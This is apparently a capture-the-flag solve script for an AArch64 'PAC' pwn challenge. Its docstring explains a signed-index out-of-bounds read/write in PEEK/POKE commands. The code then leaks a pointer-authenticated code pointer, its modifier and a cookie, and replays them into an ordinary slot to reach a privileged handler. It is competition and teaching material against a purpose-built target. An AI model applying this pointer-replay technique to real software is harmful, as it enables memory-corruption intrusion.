#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
jdxab CTF 2025 - pwn 19 "PAC"
=============================
Target: dist/pactest.elf -- AArch64 bare-metal harness (qemu-system-aarch64 -M virt).

Vuln
----
POKE/PEEK index the task table as `base + 0x1a0 + idx*8`.
* PEEK parses `idx` with a *signed* decimal parser, so negative indices are
  accepted and the bounds check degenerates to idx in [-0x30, qcap).
* POKE parses `idx` with parse_hex(), which happily accepts 16 hex digits
  ("0xffffffffffffffd6" == -42) and performs no sign check at all.
Either way the table slot area (base+0x20 .. base+0x1a0) is fully readable and
fully writable, while the PAC-protected code-pointer field lives inside it.

Bug class / PAC bypass
----------------------
Each slot carries { type, state, pacia(ctx=h_export, modifier=base),
modifier=base, argv[0], argv[1] }.
`RUN` authenticates that pointer with `blraa x9, x10` (modifier == base), so a
forged pointer is useless -- but a *replayed* one is not.  `NEW 0xe0 ...` builds
the privileged "export" descriptor and, as a side effect, stores the session
cookie ([base+0x10]) into the slot's argv[1].  PEEK leaks:
    -46 -> pacia(h_export, base)      (signed code pointer)
    -45 -> base                       (modifier)
    -43 -> cookie
We then retarget an ordinary (unprivileged) slot at h_export and let RUN take
its normal path, which calls set_mode(0) *before* dispatching -- so
[0x4021a018] becomes the real flag pointer instead of the "restricted-domain"
string.  h_export then validates argv[0] == "XCAP@" and argv[1] == cookie and
prints the flag.

Usage
-----
    python3 solve.py            # local (qemu + patched elf)
    python3 solve.py remote HOST PORT
"""
import os
import re
import socket
import subprocess
import sys
import time

BASE_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
WORK = os.path.join(BASE_DIR, 'work')
SRC_ELF = os.path.join(WORK, 'src', 'dist', 'pactest.elf')
BOOT_ELF = os.path.join(WORK, 'pactest_boot.elf')
FLAGFILE = '/tmp/pactest_flag.txt'

XCAP = 0x004050414358          # "XCAP@" little-endian
MASK48 = (1 << 48) - 1
MASK64 = (1 << 64) - 1

# ----------------------------------------------------------------------------
# qemu bootstrap
# ----------------------------------------------------------------------------
def boot_elf():
    """The stock binary aborts its self-test under qemu>=8 (FEAT_FPAC traps a
    failed `autia` instead of returning a poisoned pointer).  work/patch_boot.py
    rewrites that single `autia` into `movz` so the shell comes up.  Build it on
    demand."""
    if os.path.exists(BOOT_ELF):
        return BOOT_ELF
    subprocess.check_call([sys.executable, os.path.join(WORK, 'patch_boot.py')])
    return BOOT_ELF


def spawn_qemu(port, elf, flagfile):
    cmd = ['qemu-system-aarch64', '-M', 'virt', '-cpu', 'max', '-m', '256M',
           '-kernel', elf, '-display', 'none', '-monitor', 'none',
           '-serial', 'tcp:127.0.0.1:%d,server=on,wait=off' % port]
    if flagfile and os.path.exists(flagfile):
        cmd += ['-device', 'loader,file=%s,addr=0x48001000,force-raw=on' % flagfile]
    return subprocess.Popen(cmd, stdout=subprocess.DEVNULL,
                            stderr=subprocess.DEVNULL)


# ----------------------------------------------------------------------------
# tiny serial driver
# ----------------------------------------------------------------------------
class Conn:
    def __init__(self, host, port, timeout=10.0, retry=0.0):
        end = time.time() + max(timeout, retry)
        last = None
        while True:
            try:
                self.s = socket.create_connection((host, port), timeout=5)
                break
            except OSError as e:
                last = e
                if time.time() > end:
                    raise last
                time.sleep(0.5)
        self.buf = b''
        self.log = []

    def _fill(self, deadline):
        self.s.settimeout(max(0.05, deadline - time.time()))
        try:
            d = self.s.recv(4096)
        except (socket.timeout, OSError):
            return False
        if not d:
            return False
        self.buf += d
        return True

    def until(self, tok=b'pactest> ', timeout=15.0):
        deadline = time.time() + timeout
        while tok not in self.buf and time.time() < deadline:
            self._fill(deadline)
        i = self.buf.find(tok)
        if i < 0:
            out, self.buf = self.buf, b''
        else:
            out, self.buf = self.buf[:i + len(tok)], self.buf[i + len(tok):]
        self.log.append(out)
        return out

    def cmd(self, line, timeout=15.0):
        self.s.sendall(line.encode() + b'\n')
        return self.until(timeout=timeout)

    def text(self, line, timeout=15.0):
        return self.cmd(line, timeout).decode('latin-1')

    def close(self):
        try:
            self.s.close()
        except OSError:
            pass


# ----------------------------------------------------------------------------
# table addressing helpers
# ----------------------------------------------------------------------------
def slot_field_off(idx, field):
    """byte offset from `base` of slot[idx].field"""
    return idx * 0x30 + {'type': 0x20, 'state': 0x28, 'code': 0x30,
                         'mod': 0x38, 'arg0': 0x40, 'arg1': 0x48}[field]


def poke_idx(off):
    """POKE index for absolute table offset `off` (hex, wraps to negative)."""
    return ((off - 0x1a0) // 8) & MASK64


def peek_idx(off):
    return ((off - 0x1a0) // 8)


def parse_peek(out):
    m = re.findall(rb'([0-9a-fA-F]{16})', out)
    if not m:
        return None
    return int(m[-1], 16)


# ----------------------------------------------------------------------------
# exploit
# ----------------------------------------------------------------------------
def exploit(conn, verbose=True):
    def say(*a):
        if verbose:
            print('[.]', *a)

    conn.until()                              # banner + first prompt
    say('shell up')

    # 1) privileged descriptor -> leaks signed pointer, modifier and cookie
    assert b'OK' in conn.cmd('NEW 0xe0 0 0')
    say('slot0 = export descriptor')

    signed = parse_peek(conn.cmd('PEEK -46'))
    base = parse_peek(conn.cmd('PEEK -45'))
    cookie = parse_peek(conn.cmd('PEEK -43'))
    h_export_magic = parse_peek(conn.cmd('PEEK -44'))
    say('pacia(h_export, base) = %#018x' % signed)
    say('modifier (base)        = %#018x' % base)
    say('cookie                 = %#018x' % cookie)
    say('slot0 argv[0]          = %#018x (expect 0x4050414358 "XCAP@")'
        % h_export_magic)
    assert signed & MASK48 == 0x40001080, 'unexpected export trampoline'
    assert h_export_magic == XCAP, 'descriptor did not carry the XCAP@ magic'

    # 2) plain slot (active=1, state=1) -> RUN takes the *normal* path, so
    #    dispatch calls set_mode(0) and [0x4021a018] holds the real flag ptr.
    assert b'OK' in conn.cmd('NEW 0 0 0')
    say('slot1 = ordinary task')

    # 3) replay the PAC'd pointer into slot1 and satisfy h_export's checks
    for field, value in (('code', signed), ('mod', base),
                         ('arg0', XCAP), ('arg1', cookie)):
        off = slot_field_off(1, field)
        line = 'POKE 0x%x 0x%x' % (poke_idx(off), value)
        out = conn.text(line)
        assert 'OK' in out, 'POKE %s failed: %r' % (field, out)
    say('slot1 -> h_export, argv=("XCAP@", cookie)')

    # keep RUN's prerequisites intact (type != 0, state == 1)
    for field, value in (('type', 1), ('state', 1)):
        off = slot_field_off(1, field)
        conn.cmd('POKE 0x%x 0x%x' % (poke_idx(off), value))
    say('slot1 type/state normalised')

    # 4) fire
    out = conn.text('RUN 1')
    return out


def main():
    argv = sys.argv[1:]
    if argv and argv[0] == 'remote':
        host, port = argv[1], int(argv[2])
        conn = Conn(host, port)
        try:
            out = exploit(conn)
        finally:
            conn.close()
    else:
        flagfile = argv[0] if argv else FLAGFILE
        if not os.path.exists(flagfile):
            with open(flagfile, 'wb') as f:
                f.write(b'flag{LOCAL_PAC_19_DUMMY_VALUE}\n')
        port = 45999
        p = spawn_qemu(port, boot_elf(), flagfile)
        try:
            conn = Conn('127.0.0.1', port)
            try:
                out = exploit(conn)
            finally:
                conn.close()
        finally:
            p.terminate()
            try:
                p.wait(timeout=5)
            except subprocess.TimeoutExpired:
                p.kill()

    print('=' * 70)
    print(out)
    print('=' * 70)
    m = re.search(r'(?:jdxab|flag)\{[^}]*\}', out)
    if m:
        print('[+] FLAG:', m.group(0))
        return 0
    print('[-] no flag pattern in output')
    return 1


if __name__ == '__main__':
    sys.exit(main())
